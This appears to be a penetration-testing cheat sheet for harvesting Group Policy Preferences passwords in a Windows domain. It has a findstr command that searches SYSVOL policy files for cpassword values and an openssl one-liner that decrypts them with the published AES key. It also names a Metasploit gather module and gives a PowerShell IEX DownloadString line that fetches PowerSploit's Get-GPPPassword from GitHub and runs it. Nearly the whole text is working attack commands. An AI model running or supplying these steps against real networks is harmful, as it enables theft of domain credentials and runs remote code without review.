`findstr /S /I cpassword \\FQDN\sysvol\FQDN\policies\*.xml`

## Password Decryption

https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-gppref/2c15cbf0-f086-4c74-8b70-1f2fa45dd4be

https://github.com/nixawk/hello-python2/blob/master/crypto/gpp_password_decrypt.py

`echo 'password_in_base64' | base64 -d | openssl enc -d -aes-256-cbc -K 4e9906e8fcb66cc9faf49310620ffee8f496e806cc057990209b09a433b66c1b -iv 0000000000000000`



`post/windows/gather/credentials/gpp`

```
IEX (New-Object Net.WebClient).DownloadString("https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Exfiltration/Get-GPPPassword.ps1")
Get-GPPPassword
```

